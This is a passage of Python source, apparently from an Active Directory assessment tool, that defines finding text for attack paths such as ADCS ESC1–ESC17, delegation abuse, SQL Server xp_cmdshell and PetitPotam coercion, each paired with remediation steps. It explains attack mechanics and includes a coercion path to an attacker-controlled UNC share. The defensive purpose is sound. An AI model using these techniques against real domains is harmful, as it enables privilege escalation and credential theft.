            "'{source_identity}'.",
            "If the membership IS required, scope what {target} can reach instead: "
            "review every object whose DACL grants rights to {target} and tighten "
            "the over-broad grant to a named, tier-appropriate group so the "
            "inherited attack edge no longer exists.",
            "Audit group membership periodically (Event ID 4728/4729/4756) and "
            "enforce tiering boundaries.",
        ),
    },
    "adcsesc1": {
        "short": "{source} can enroll in misconfigured certificate template {template} and impersonate any domain user.",
        "long": (
            "ADCS ESC1: the certificate template {template} allows {source_type} "
            "{source} to request certificates where the subject alternative name "
            "(SAN) is supplied by the requester. By specifying a privileged user "
            "(e.g. Domain Admin) in the SAN, the attacker obtains a certificate "
            "that authenticates as that user via PKINIT, fully compromising "
            "{target}."
        ),
        "remediation": (
            "Disable 'Enrollee supplies subject' on template {template}, or require manager approval for enrollment.",
            "Restrict enrollment permissions on {template} to authorized identities only.",
            "Do not count on strong certificate binding to close this. KB5014754 Full "
            "enforcement is a domain controller setting, and a request that supplies its "
            "own subject can also carry the SID of the account it impersonates, which "
            "satisfies strong binding. Keep Full enforcement on the domain controllers as "
            "defence in depth, but only the template change above removes ESC1.",
        ),
    },
    "unconstraineddelegation": {
        "short": "{source} can capture the TGT of any user that authenticates to it.",
        "long": (
            "{source} is marked TRUSTED_FOR_DELEGATION (unconstrained delegation). "
            "Any user that authenticates to {source}, including Domain Admins "
            "coerced via the Printer Bug / PetitPotam, deposits a forwardable "
            "TGT in {source}'s LSASS. The attacker dumps the TGT and pivots as "
            "that user to {target}."
        ),
        "remediation": (
            "Remove TRUSTED_FOR_DELEGATION from {source} unless strictly required; prefer constrained or resource-based delegation.",
            "Add tier-0 accounts to Protected Users or flag 'Account is sensitive and cannot be delegated'.",
        ),
    },
    "mssql_linked_server_lateral": {
        "short": (
            "Linked server from {source} lets a login on {source} run "
            "Transact-SQL on {target} under the linked-server login mapping."
        ),
        "long": (
            "A SQL Server linked server is configured from {source} to {target}, "
            "so a login authenticated to {source} can run Transact-SQL statements "
            "on {target} through the linked-server login mapping. The mapping runs "
            "those statements on {target} as {execution_identity}: the "
            "effective operator on {target} is that account, not the user who "
            "reached {source}. Where that account is privileged on {target}, this "
            "provides a lateral-movement path onto {target}, and where outbound "
            "remote procedure calls are enabled it extends to native command "
            "execution on the remote host. The capability is configured and "
            "reachable but has not yet been exercised."
        ),
        "remediation": (
            "Audit the linked servers configured on {source} and remove any that "
            "are no longer required.",
            "Where a linked server is needed, map its login to a dedicated "
            "low-privilege account rather than a shared or administrative login, "
            "and avoid impersonating the caller's security context.",
            "Disable outbound remote procedure calls (RPC Out) on the linked "
            "server unless a business process depends on it.",
        ),
    },
    "xp_cmdshell": {
        "short": (
            "Sysadmin on the SQL Server hosted by {target} allows running "
            "operating-system commands on {target} as the SQL Server service "
            "account: {xp_cmdshell_plan}."
        ),
        "long": (
            "The SQL Server instance on {target} can execute operating-system "
            "commands when a session holds sysadmin. Having reached sysadmin on "
            "that instance, an attacker runs commands on {target} as "
            "{execution_identity}: a full host code-execution capability. In "
            "this path, {xp_cmdshell_plan}. When the sysadmin session was "
            "obtained through a linked-server login mapping, that account is the "
            "effective operator on {target} rather than the originating user."
        ),
        "remediation": (
            "Close the way in: remove sysadmin from every login that does not "
            "administer the server (audit sys.server_role_members), and for a "
            "linked server map the remote login to an account that is not sysadmin.",
            "Revoke EXECUTE on xp_cmdshell in the master database from every login "
            "that does not administer the server, and remove the xp_cmdshell proxy "
            "credential where present (EXEC sp_xp_cmdshell_proxy_account NULL;).",
            "Disabling xp_cmdshell (EXEC sp_configure 'xp_cmdshell', 0; RECONFIGURE;) "
            "does not stop a sysadmin, who can enable it again at will and cannot be "
            "denied that setting. Keep it disabled as defense in depth, and alert on "
            "its configuration change (SQL Server error-log message 15457) as a "
            "detection signal.",
            "Run the SQL Server service under a low-privilege account so a command "
            "that does run reaches as little as possible.",
        ),
    },
    "adcsesc2": {
        "short": (
            "{source} can enroll in certificate template {template}, "
            "which grants the Any Purpose EKU (or no EKU at all), so the issued "
            "certificate can be used to authenticate as any user."
        ),
        "long": (
            "ADCS ESC2 abuses a certificate template whose extended key usage is "
            "either the Any Purpose OID (2.5.29.37.0) or empty. A certificate "
            "with no usage restriction can be presented for client authentication, "
            "so {source_type} {source} (who holds enrollment rights on {template} "
            "and faces no manager approval and no enrollment-agent signature "
            "requirement) can request a certificate and then use it to log in as "
            "another identity. Unlike ESC1 the subject is not supplied by the "
            "requester; the escalation instead depends on how the certificate is "
            "later mapped to an account (for example paired with a weak "
            "certificate-to-account mapping), which lets the attacker pivot toward "
            "{target}."
        ),
        "remediation": (
            "Remove the Any Purpose EKU from {template} and assign only the "
            "specific extended key usages the template legitimately needs; a "
            "template used for authentication should carry a restricted EKU set, "
            "never Any Purpose or an empty EKU list.",
            "Require CA manager approval (set the CT_FLAG_PEND_ALL_REQUESTS "
            "enrollment flag) so a certificate is never issued automatically from "
            "this template.",
            "Restrict enrollment permissions on {template} to only the identities "
            "that must request it, and remove enrollment rights from broad groups "
            "such as Domain Users and Authenticated Users.",
            "Apply the KB5014754 strong certificate mapping enforcement on domain "
            "controllers so a certificate cannot be silently mapped to a "
            "higher-privileged account.",
        ),
    },
    "adcsesc3": {
        "short": (
            "{source} can enroll in the enrollment-agent template "
            "{template}, obtain a Certificate Request Agent certificate, and then "
            "request certificates on behalf of any other user."
        ),
        "long": (
            "ADCS ESC3 abuses a certificate template that carries the Certificate "
            "Request Agent EKU (1.3.6.1.4.1.311.20.2.1). The attack has two halves. "
            "First, {source_type} {source} enrolls in the agent template (it has "
            "enrollment rights, no manager approval, and no enrollment-agent "
            "signature requirement) and receives an enrollment-agent certificate. "
            "Second, the attacker uses that agent certificate to co-sign a request "
            "on a second template that permits enrollment-on-behalf-of, minting a "
            "client-authentication certificate for a privileged target. "
            "Authenticating with that certificate via PKINIT then impersonates the "
            "target and compromises {target}."
        ),
        "remediation": (
            "Restrict enrollment on the enrollment-agent template {template} to a "
            "small, explicitly approved set of certificate-management operators; "
            "remove enrollment rights from Domain Users and Authenticated Users.",
            "Require CA manager approval on {template} so an enrollment-agent "
            "certificate is never issued automatically.",
            "On the CA, configure enrollment-agent restrictions (Restricted "
            "Enrollment Agents on the Enrollment Agents tab in the CA properties) "
            "so an agent certificate can only enroll for a defined set of "
            "templates and target principals.",
            "Audit every template that accepts an enrollment-agent signature and "
            "remove the on-behalf-of capability where it is not required.",
        ),
    },
    "adcsesc4": {
        "short": (
            "{source} holds write access over certificate template "
            "{template}, so it can rewrite the template's configuration into an "
            "ESC1-style misconfiguration and then enroll to impersonate a "
            "privileged user."
        ),
        "long": (
            "ADCS ESC4 is a control-plane weakness: {source_type} {source} holds a "
            "write-equivalent right (GenericAll, GenericWrite, WriteDacl, "
            "WriteOwner, or Owns) over the certificate template object {template}. "
            "Any of these lets the attacker modify the template's attributes (for "
            "example enabling ENROLLEE_SUPPLIES_SUBJECT, adding a client "
            "authentication EKU, granting itself enrollment rights, and clearing "
            "the manager-approval flag), which turns the template into the ESC1 "
            "condition. The attacker then enrolls, supplies a privileged subject, "
            "and authenticates with the issued certificate to compromise {target}. "
            "Write access on the template alone is sufficient; no pre-existing "
            "template flag is required."
        ),
        "remediation": (
            "Remove the excessive write rights on {template}: using dsacls or "
            "Set-Acl on the template object, revoke GenericAll / GenericWrite / "
            "WriteDacl / WriteOwner from any non-Tier-0 principal so only PKI "
            "administrators can modify it.",
            "Set the template owner to a Tier-0 PKI administration group rather "
            "than an ordinary user or an over-broad group.",
            "After removing the rights, inspect {template} for any ESC1-style "
            "changes the attacker may already have applied (enrollee-supplies-"
            "subject, added client-auth EKU, relaxed approval) and restore the "
            "intended secure configuration.",
            "Audit the ACLs of every certificate template and PKI container with "
            "Get-Acl / dsacls and treat template write access as a Tier-0 privilege.",
        ),
    },
    "adcsesc5": {
        "short": (
            "{source} holds write access over a PKI infrastructure "
            "object ({target}), letting it tamper with the CA trust configuration "
            "and forge or trust attacker-controlled certificates."
        ),
        "long": (
            "ADCS ESC5 covers write-level control (GenericAll, GenericWrite, "
            "WriteDacl, WriteOwner, or Owns) over the high-value PKI objects that "
            "underpin certificate trust: the NTAuthStore (which lists the CAs "
            "trusted for domain client authentication), the Root CA and AIA CA "
            "objects, and the Enterprise CA object itself. {source_type} {source} "
            "with such a right on {target} can, for example, publish an "
            "attacker-controlled CA into NTAuth so that certificates it issues are "
            "trusted for logon, or otherwise reconfigure the CA to mint "
            "authentication certificates for privileged identities. Because these "
            "objects govern the whole PKI trust chain, compromising one is "
            "equivalent to controlling certificate-based authentication across the "
            "domain."
        ),
        "remediation": (
            "Restrict the ACL on the affected PKI object ({target}) so only Tier-0 "
            "PKI administrators hold write access; use dsacls / Set-Acl to revoke "
            "GenericAll / GenericWrite / WriteDacl / WriteOwner from every other "
            "principal.",
            "Review the NTAuthCertificates object in the forest Configuration "
            "partition and remove from that object any CA certificate that should "
            "not be trusted for domain authentication, then run certutil -pulse on "
            "each domain controller. Deleting a certificate from a server's local "
            "NTAuth copy leaves the object unchanged, and a domain controller keeps "
            "trusting it until its own copy is refreshed.",
            "Set the owner of each PKI container (NTAuthStore, Root CA, AIA, "
            "Enterprise CA) to a Tier-0 group and treat these objects as part of "
            "the identity control plane.",
            "Enable auditing on the PKI containers so any future change to their "
            "ACL or contents is logged and alerted on.",
        ),
    },
    "adcsesc6": {
        "short": (
            "The CA has the EDITF_ATTRIBUTESUBJECTALTNAME2 flag set, so "
            "{source} can request a certificate from an authentication template "
            "and inject an arbitrary subject alternative name to impersonate any "
            "user."
        ),
        "long": (
            "ADCS ESC6 is a CA-wide misconfiguration: the certification authority "
            "has EDITF_ATTRIBUTESUBJECTALTNAME2 enabled in its policy flags, which "
            "lets a requester specify an arbitrary subject alternative name (SAN) "
            "as a request attribute regardless of the template's settings. That "
            "makes ESC6 effectively an ESC1 that applies to EVERY authentication "
            "template the CA issues, not just a specific misconfigured one. "
            "{source_type} {source}, holding enrollment rights on any client "
            "authentication template with no manager approval, requests a "
            "certificate while supplying a privileged UPN in the SAN attribute, "
            "then authenticates with it via PKINIT to compromise {target}."
        ),
        "remediation": (
            "Disable the EDITF_ATTRIBUTESUBJECTALTNAME2 flag on the CA and restart "
            "the certificate service: run certutil -config '<ca_host>\\<ca_name>' "
            "-setreg policy\\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2, then "
            "Restart-Service certsvc.",
            "Confirm the flag is cleared afterward with certutil -getreg "
            "policy\\EditFlags and validate that new requests can no longer supply "
            "an arbitrary SAN.",
            "Enforce strong certificate mapping on domain controllers as part of "
            "the KB5014754 rollout so a mis-mapped certificate is rejected even if "
            "one is issued.",
            "Review certificates already issued while the flag was active and "
            "revoke any that carry an unexpected subject alternative name.",
        ),
    },
    "adcsesc7": {
        "short": (
            "{source} holds CA management rights (ManageCA / "
            "ManageCertificates) over the Enterprise CA {target}, letting it "
            "reconfigure the CA or approve its own request to obtain a privileged "
            "certificate."
        ),
        "long": (
            "ADCS ESC7 covers a principal with CA administrative rights on the "
            "Enterprise CA object. {source_type} {source} holds ManageCA and/or "
            "ManageCertificates over {target}. With ManageCA the attacker can "
            "change CA policy: for example enabling EDITF_ATTRIBUTESUBJECTALTNAME2 "
            "(turning the whole CA into ESC6) or re-adding a vulnerable template. "
            "With ManageCertificates (certificate manager / officer) the attacker "
            "can approve a request that was left pending, so it can submit a "
            "request for a privileged identity on an approval-gated template and "
            "then approve it itself. Either path yields an authentication "
            "certificate for a privileged account and compromises the domain."
        ),
        "remediation": (
            "Remove Manage CA and Issue and Manage Certificates rights from every "
            "non-Tier-0 principal on {target}: set them from the CA Security tab "
            "in certsrv.msc (or certutil -setreg CA\\Security) so only PKI "
            "administrators retain them.",
            "Separate the certificate-manager (officer) role from ordinary users "
            "and restrict it to a dedicated, monitored group.",
            "As an alternative safeguard, once the two roles sit with separate "
            "accounts, enable role separation on {target} (the "
            "RoleSeparationEnabled CA setting, applied on a Certificate Services "
            "restart). The CA then refuses any account holding both CA "
            "Administrator and Certificate Manager, so ManageCA cannot be turned "
            "into issuing a certificate by the same account. Removing ManageCA "
            "from whoever should not hold it remains the primary fix.",
            "Review the CA policy flags (certutil -getreg policy\\EditFlags) for "
            "any change an attacker with ManageCA could have made, in particular "
            "EDITF_ATTRIBUTESUBJECTALTNAME2, and revert it.",
            "Enable CA audit logging (certutil -setreg CA\\AuditFilter 127; "
            "Restart-Service certsvc) so future CA-configuration and "
            "request-approval events are recorded.",
        ),
    },
    "adcsesc8": {
        "short": (
            "The CA exposes an HTTP web-enrollment endpoint, so a "
            "coerced machine's authentication can be relayed to it to obtain a "
            "certificate for that machine (including a domain controller)."
        ),
        "long": (
            "ADCS ESC8 abuses the CA's HTTP web-enrollment interface "
            "(certsrv / the certificate enrollment web service), which by default "
            "accepts NTLM authentication with no channel binding. Any principal "
            "who can capture or coerce a victim's NTLM authentication (commonly a "
            "domain controller coerced via a printer-bug / EFSRPC trigger) relays "
            "that authentication to the web-enrollment endpoint and requests a "
            "client authentication certificate as the victim. A certificate for a "
            "domain controller's machine account can then be used to authenticate "
            "and replicate the directory, so ESC8 escalates straight to domain "
            "compromise of {target}. The relay only requires the victim to hold "
            "any valid domain credential, which makes it cross-forest capable."
        ),
        "remediation": (
            "Enforce SMB signing and, where possible, disable NTLM in favour of "
            "Kerberos so the coercion-to-relay chain has no authentication to "
            "capture.",
            "Enforce LDAP signing and channel binding on domain controllers so a "
            "coerced authentication cannot be relayed to the directory either.",
            "Reduce which accounts can be coerced by hardening the coercion "
            "triggers (Print Spooler, EFSRPC, DFS) on domain controllers and "
            "servers.",
            "For the web-enrollment endpoint itself, apply the fix called out for "
            "the exact transport this route relayed over in the Web Enrollment "
            "Transport detail on this finding.",
        ),
    },
    "adcsesc9": {
        "short": (
            "Certificate template {template} carries the "
            "CT_FLAG_NO_SECURITY_EXTENSION flag, so a certificate {source} enrolls "
            "omits the SID binding and can be mapped to a privileged account."
        ),
        "long": (
            "ADCS ESC9 abuses a certificate template whose "
            "msPKI-Enrollment-Flag includes CT_FLAG_NO_SECURITY_EXTENSION, which "
            "tells the CA NOT to embed the szOID_NTDS_CA_SECURITY_EXT SID security "
            "extension in the issued certificate. Without that extension the domain "
            "controller falls back to weak, name-based certificate-to-account "
            "mapping. {source_type} {source}, holding enrollment rights on the "
            "client authentication template {template} with no manager approval, "
            "can (typically after altering a controllable account's UPN, or "
            "combined with a shadow-credential / password-reset primitive) enroll "
            "a certificate that a DC then maps to a privileged victim, "
            "authenticating as them and compromising {target}."
        ),
        "remediation": (
            "Clear the CT_FLAG_NO_SECURITY_EXTENSION flag on {template} so issued "
            "certificates carry the szOID_NTDS_CA_SECURITY_EXT SID extension and "
            "bind strongly to the enrolling account.",
            "Set StrongCertificateBindingEnforcement to 2 (Full enforcement) on "
            "domain controllers per KB5014754 so a certificate without the SID "
            "extension is rejected for authentication.",
            "Restrict enrollment on {template} and remove it from broad groups so "
            "a low-privileged principal cannot request it.",
            "Protect the write paths that let an attacker change a victim's UPN or "
            "add a key credential (the pairing ESC9 depends on) by auditing "
            "GenericWrite / GenericAll on user objects.",
        ),
    },
    "adcsesc10": {
        "short": (
            "A domain controller uses weak certificate mapping, so a "
            "certificate {source} enrolls from template {template} can be mapped "
            "to a privileged account via its UPN."
        ),
        "long": (
            "ADCS ESC10 abuses weak certificate-to-account mapping configured on "
            "domain controllers: either the UPN mapping registry value "
            "(CertificateMappingMethods including the UPN bit) or "
            "StrongCertificateBindingEnforcement left below Full. When mapping is "
            "weak, a DC authenticates a certificate by matching a name field "
            "instead of the strong SID binding. {source_type} {source}, able to "
            "enroll in the client authentication template {template} and to control "
            "or set a victim's userPrincipalName (or set it to a privileged "
            "account's UPN), obtains a certificate the DC then maps to that "
            "victim, authenticating as them and compromising {target}. ESC10 is "
            "the DC-side mapping analogue of ESC9's template-side flag."
        ),
        "remediation": (
            "Set StrongCertificateBindingEnforcement to 2 (Full enforcement) on "
            "all domain controllers per KB5014754 so certificate authentication "
            "requires the strong SID binding.",
            "Remove weak mapping methods from the SCHANNEL CertificateMappingMethods "
            "registry value so a certificate cannot be mapped by UPN or email "
            "alone.",
            "Restrict who can modify userPrincipalName on user objects (audit "
            "GenericWrite / GenericAll) so an attacker cannot point a victim UPN at "
            "a privileged account.",
            "Restrict enrollment on {template} to authorized identities and require "
            "manager approval where feasible.",
        ),
    },
    "adcsesc11": {
        "short": (
            "The CA's ICertPassage RPC interface does not enforce "
            "packet encryption, so a coerced machine's authentication can be "
            "relayed to it to obtain a certificate as that machine."
        ),
        "long": (
            "ADCS ESC11 is the RPC-interface counterpart of ESC8. The CA exposes "
            "the ICertPassage Remote Protocol (MS-ICPR) over RPC, and when the CA "
            "does not require IF_ENFORCEENCRYPTICERTREQUEST (packet privacy), a "
            "requester's authentication can be relayed to the RPC endpoint to enrol "
            "a certificate on the victim's behalf. As with ESC8, coercing a "
            "domain controller's authentication and relaying it to the CA yields a "
            "certificate for the DC machine account, which then authenticates and "
            "replicates the directory: full domain compromise of {target}. The "
            "relay only needs any valid domain credential, so it is cross-forest "
            "capable."
        ),
        "remediation": (
            "Enable RPC request encryption on the CA: set the "
            "IF_ENFORCEENCRYPTICERTREQUEST interface flag (certutil -setreg "
            "CA\\InterfaceFlags +IF_ENFORCEENCRYPTICERTREQUEST) and restart the "
            "certificate service so relayed unencrypted requests are rejected.",
            "Enforce SMB signing and prefer Kerberos over NTLM so the coercion-to-"
            "relay chain has no authentication to capture.",
            "Harden the coercion triggers (Print Spooler, EFSRPC, DFS) on domain "
            "controllers so a machine account cannot be forced to authenticate to "
            "an attacker.",
            "Monitor the CA for certificate requests originating from unexpected "
            "hosts, particularly certificates issued to machine accounts.",
        ),
    },
    "adcsesc12": {
        "short": (
            "ADCS ESC12. The certificate authority keeps its private key in a "
            "YubiHSM2, but the password the key storage provider uses to reach the "
            "HSM is stored in clear text on {source}, so whoever administers that "
            "host can sign certificates with the CA key."
        ),
        "long": (
            "ADCS ESC12 concerns a certificate authority whose private key is held "
            "in a Yubico YubiHSM2 through the YubiHSM Key Storage Provider. The "
            "provider authenticates to the HSM with an authentication-key password "
            "stored in clear text in the CA host registry (HKLM\\SOFTWARE\\Yubico"
            "\\YubiHSM, value AuthKeysetPassword), and it does not check which "
            "account is calling it. An administrator of {source}, or any account "
            "that can read that registry value, can therefore use the CA signing "
            "key without ever exporting it, by re-associating the CA certificate "
            "with the HSM key and signing a certificate that names any principal. Such a "
            "certificate is trusted by every domain controller for logon, so the "
            "path reaches {target} and full domain compromise. The HSM still stops "
            "the key being copied, but it does not stop its use by anyone who "
            "controls the CA host. ADscan reports this from two read-only registry "
            "reads by a proven administrator of the CA host and never reads the "
            "stored password itself."
        ),
        "remediation": (
            "Restrict read access to HKLM\\SOFTWARE\\Yubico\\YubiHSM (and the "
            "Wow6432Node copy) on the CA host to SYSTEM, removing Administrators "
            "and every other principal, so the stored password cannot be read by "
            "an interactive or remote session.",
            "Treat the CA host as Tier 0. Limit local administrators and "
            "interactive or remote logon to the PKI administrators, and remove "
            "any local administrator path to it found in this assessment.",
            "After access is reduced, rotate the YubiHSM authentication key the "
            "provider uses and update the stored value, so a password already "
            "read stops working.",
            "Audit read access to the YubiHSM registry key (a SACL raising Event "
            "4663) and remote registry use against the CA host (Event 5145 on the "
            "winreg pipe).",
        ),
    },
    "adcsesc13": {
        "short": (
            "Certificate template {template} has an issuance-policy OID "
            "linked to a group, so a certificate {source} enrolls yields a logon "
            "ticket whose PAC carries that group's privileges."
        ),
        "long": (
            "ADCS ESC13 abuses an issuance policy that is linked to an Active "
            "Directory group through the msDS-OIDToGroupLink attribute. When a "
            "certificate template carries such an issuance-policy OID, a "
            "certificate issued from it makes the authenticating account a member "
            "of the linked group for the duration of that logon: the group SID is "
            "injected into the Kerberos PAC even though the account is not a real "
            "member. {source_type} {source}, holding enrollment rights on "
            "{template} with no manager approval, enrolls and authenticates via "
            "PKINIT to obtain a TGT whose PAC carries the linked group's SID. If "
            "that group is privileged, the attacker gains its rights and can reach "
            "{target}. The elevation lives only in that ticket, so it must be used "
            "directly rather than re-authenticating with the account's password."
        ),
        "remediation": (
            "Remove the msDS-OIDToGroupLink value from the issuance-policy OID "
            "object unless the group-membership-via-certificate behaviour is "
            "deliberately required, and never link an issuance policy to a "
            "privileged group.",
            "Restrict enrollment on {template} to authorized identities and require "
            "manager approval so a low-privileged principal cannot mint the "
            "group-bearing certificate.",
            "Audit every issuance policy for a group link (Get-ADObject over the "
            "OID container) and treat any link to a Tier-0 group as a critical "
            "finding.",
            "Enable ADCS issuance auditing (Event IDs 4886 / 4887) so enrollment "
            "in the affected template is logged.",
        ),
    },
    "adcsesc14": {
        "short": (
            "Certificate template {template} relies on weak SAN-based "
            "mapping (altSecurityIdentities), so a certificate {source} enrolls can "
            "be mapped to a privileged account."
        ),
        "long": (
            "ADCS ESC14 abuses weak explicit certificate mapping via the "
            "altSecurityIdentities attribute together with a template that requires "
            "a SAN-based (UPN or email) subject. When a victim account has a weak "
            "altSecurityIdentities mapping (or when an attacker who can write that "
            "attribute adds one pointing at a certificate it can obtain), a "
            "certificate is mapped to that account without the strong SID binding. "
            "{source_type} {source}, able to enroll in {template} (which requires "
            "SAN-based mapping, has no manager approval, and is enrollable by a "
            "non-Tier-0 principal), obtains a certificate that a domain controller "
            "then maps to a privileged victim, authenticating as them and reaching "
            "{target}."
        ),
        "remediation": (
            "Replace weak altSecurityIdentities mappings with a strong form "
            "(X509:<SKI> or the issuer+serial pairing) and remove subject-only, "
            "issuer-subject, or email-based mappings from every account.",
            "Enforce StrongCertificateBindingEnforcement = 2 on domain controllers "
            "per KB5014754 so weak explicit mappings are rejected.",
            "Restrict write access to the altSecurityIdentities attribute (audit "
            "GenericWrite / WriteProperty on user objects) so an attacker cannot "
            "add a self-serving mapping.",
            "Restrict enrollment on {template} and require manager approval where "
            "feasible.",
        ),
    },
    "adcsesc15": {
        "short": (
            "Schema V1 template {template} lets {source} supply "
            "the subject AND inject application policies, so it can request a "
            "certificate usable for client authentication and impersonate any user."
        ),
        "long": (
            "ADCS ESC15 (also called EKUwu, CVE-2024-49019) abuses a schema "
            "version 1 certificate template that allows the enrollee to supply the "
            "subject (ENROLLEE_SUPPLIES_SUBJECT). On a V1 template the certification "
            "authority honours application policies the requester injects into the "
            "request, overriding the template's configured EKU. {source_type} "
            "{source}, holding enrollment rights on {template} with no manager "
            "approval, abuses this one of two documented ways. Method A (Schannel "
            "/ Pass-the-Certificate): inject a Client Authentication application "
            "policy and set the subject alternative name to the victim, then "
            "present the issued certificate on an LDAPS bind (SASL EXTERNAL) as the "
            "victim. This is the fewer-dependency route (one certificate, one "
            "template, no enrollment agent); it cannot use PKINIT because the "
            "certificate's EKU stays Server Authentication, so the identity is "
            "asserted over Schannel. Method B (on-behalf-of): inject a Certificate "
            "Request Agent application policy, use the issued certificate as an "
            "enrollment agent to request a second certificate on behalf of the "
            "victim from a client-authentication template, then authenticate that "
            "second certificate via PKINIT. Either route compromises {target}."
        ),
        "remediation": (
            "Apply Microsoft's CVE-2024-49019 update on the CA so the CA ignores "
            "attacker-supplied application policies in requests.",
            "Migrate {template} away from schema version 1 to a version 2 or 3 "
            "template, or disable the enrollee-supplies-subject flag so the subject "
            "cannot be attacker-controlled.",
            "Restrict enrollment on {template} to authorized identities and require "
            "manager approval where feasible.",
            "Enforce strong certificate mapping on domain controllers per "
            "KB5014754 so a mis-issued certificate cannot be mapped to a privileged "
            "account.",
        ),
    },
    "adcsesc16": {
        "short": (
            "The CA omits the SID security extension from every "
            "certificate it issues, so a certificate {source} obtains can be mapped "
            "to a privileged account through weak name-based mapping."
        ),
        "long": (
            "ADCS ESC16 is a CA-wide weakness: the certification authority is "
            "configured to leave the szOID_NTDS_CA_SECURITY_EXT SID security "
            "extension out of every certificate it issues (the extension OID "
            "1.3.6.1.4.1.311.25.2 is present in the CA's DisableExtensionList). "
            "Without that extension a domain controller cannot bind a certificate "
            "to an account by SID and falls back to weaker name-based mapping: for "
            "the whole CA, not a single template. {source_type} {source} can then "
            "obtain a certificate (from any enrollable authentication template) "
            "and, combined with a controllable name attribute or weak DC mapping, "
            "have it mapped to a privileged victim, authenticating as them and "
            "compromising {target}. ESC16 is ESC9 raised from template scope to "
            "CA scope."
        ),
        "remediation": (
            "Re-enable the SID security extension on the CA by removing the OID "
            "1.3.6.1.4.1.311.25.2 from the disable list (certutil -setreg "
            "CA\\DisableExtensionList -1.3.6.1.4.1.311.25.2) and restart the "
            "certificate service so new certificates carry strong SID binding.",
            "Set StrongCertificateBindingEnforcement to 2 (Full enforcement) on "
            "domain controllers per KB5014754 while certificates are reissued.",
            "Reissue certificates that were issued while the extension was "
            "suppressed, since they cannot be mapped strongly.",
            "Confirm the fix with certutil -getreg CA\\DisableExtensionList and by "
            "dumping a newly issued certificate to verify the SID extension is "
            "present.",
        ),
    },
    "adcsesc17": {
        "short": (
            "{source} can obtain a Server Authentication certificate "
            "from template {template} and use it to impersonate a trusted service, "
            "stand up a rogue TLS endpoint, or support a relay chain."
        ),
        "long": (
            "ADCS ESC17 covers certificate templates that let an attacker mint a "
            "Server Authentication-capable certificate in a way that enables "
            "downstream impersonation, relay, or TLS abuse. In practice the "
            "template combines dangerous enrollment rights with subject control, so "
            "{source_type} {source} can request a certificate that clients trust "
            "for server identity. That certificate can then be used to impersonate "
            "infrastructure clients authenticate to, to stand up a rogue TLS or "
            "LDAPS endpoint for an adversary-in-the-middle position, or to support "
            "relay chains, capturing or replaying authentication material and "
            "pivoting toward {target}. Unlike the client-auth ESCs this is a "
            "server-identity abuse, so its impact is machine impersonation and "
            "credential interception rather than direct PKINIT logon."
        ),
        "remediation": (
            "Restrict enrollment on Server Authentication templates such as "
            "{template} to the specific service accounts and administrators that "
            "must request them; remove enrollment rights from broad groups.",
            "Disable the enrollee-supplies-subject flag on server-auth templates "
            "where it is not strictly required so the subject cannot be "
            "attacker-controlled.",
            "Require CA manager approval on server-auth templates so a certificate "
            "is never issued automatically to an ordinary principal.",
            "Enforce LDAP channel binding and SMB signing, and prefer Kerberos "
            "over NTLM, so a rogue server-auth certificate cannot be leveraged into "
            "a relay or interception position.",
        ),
    },
    "certighost": {
        "short": (
            "The certificate authority {target} "
            "trusts a requester-supplied domain controller, so {source} can obtain "
            "a certificate that authenticates as a domain controller and take over "
            "the domain."
        ),
        "long": (
            "Certighost (CVE-2026-54121) abuses the certificate authority's "
            "domain-controller chase fallback. When a certificate request cannot "
            "be matched to a known machine, an unpatched certificate authority "
            "reads the requester-supplied cdc (client domain controller) and rmd "
            "(remote machine object) request attributes and contacts the supplied "
            "host as though it were a real domain controller, without verifying "
            "that it is one. {source_type} {source}, holding only ordinary domain "
            "credentials, points the certificate authority {target} at an "
            "attacker-controlled host that presents a forged domain-controller "
            "identity and receives a certificate that authenticates as a domain "
            "controller. Authenticating with that certificate through Kerberos "
            "PKINIT yields a ticket as the domain controller machine account, "
            "which carries directory replication rights and leads to full domain "
            "credential extraction. The avenue is reachable only when the "
            "certificate authority has the chase fallback enabled "
            "(EDITF_ENABLECHASECLIENTDC) and its host has not received the July "
            "2026 update that adds domain-controller validation. ADscan reports "
            "this exposure from read-only configuration and patch-level analysis "
            "and does not request a certificate or change the environment."
        ),
        "remediation": (
            "Apply the July 2026 Microsoft security update on the certificate "
            "authority host so the chase path validates that the supplied host is "
            "a genuine domain controller before trusting it.",
            "Disable the chase fallback on the certificate authority by clearing "
            "the EDITF_ENABLECHASECLIENTDC policy flag and restarting the CA "
            "service (certutil -setreg policy\\EditFlags "
            "-EDITF_ENABLECHASECLIENTDC, then net stop certsvc and net start "
            "certsvc), unless an operational dependency genuinely requires it, and "
            "confirm the change with certutil -getreg policy\\EditFlags.",
            "Enforce strong certificate mapping on domain controllers "
            "(StrongCertificateBindingEnforcement per KB5014754) so a mis-issued "
            "certificate cannot be mapped to a domain controller account.",
            "Monitor certificate issuance for domain-controller certificates "
            "requested by non-domain-controller principals (Event IDs 4886 and "
            "4887 on the CA) and review machine-account and Kerberos activity "
            "(4741, 4768, 4769) for impersonation.",
        ),
    },
    "petitpotam": {
        "short": (
            "{source} can force {target} to authenticate to an "
            "attacker-chosen host over MS-EFSRPC, capturing or relaying the "
            "victim machine's credentials."
        ),
        "long": (
            "PetitPotam abuses the Encrypting File System Remote Protocol "
            "(MS-EFSRPC). Its EfsRpcOpenFileRaw and related methods take a file "
            "path, and when that path points at an attacker-controlled UNC "
            "(\\\\attacker\\share\\file), the targeted machine {target} connects "
            "back and authenticates as its own machine account. {source_type} "
            "{source} calls the coercion method against {target} (originally over "
            "the \\PIPE\\lsarpc named pipe, reachable even unauthenticated on early "
            "unpatched hosts) and captures the incoming authentication. That "
            "machine-account authentication is then relayed: classically to an "
            "ADCS web-enrollment endpoint (ESC8) to obtain a certificate for the "
            "victim, most damagingly a domain controller, turning a coercion "
            "primitive into domain compromise."
        ),
        "remediation": (
            "Apply the current Windows updates that address EFSRPC coercion and "
            "follow Microsoft's guidance in KB5005413 to protect against NTLM "
            "relay attacks.",
            "Enable SMB signing everywhere and enforce LDAP signing plus channel "
            "binding on domain controllers so coerced authentication cannot be "
            "relayed.",
            "Deploy RPC filters to block the MS-EFSRPC interface from untrusted "
            "networks (netsh rpc filter) where EFS remote management is not needed.",
            "Where practical, disable NTLM in favour of Kerberos so a coerced "
            "authentication yields nothing relayable, and remove ADCS HTTP web "
            "enrollment (the common relay target).",
        ),
    },
    "printerbug": {
        "short": (
            "{source} can force {target} to authenticate to an "
            "attacker-chosen host through the Print System Remote Protocol "
            "(MS-RPRN), capturing or relaying the victim machine's credentials."
        ),
        "long": (
            "The PrinterBug abuses the Print System Remote Protocol (MS-RPRN). Its "
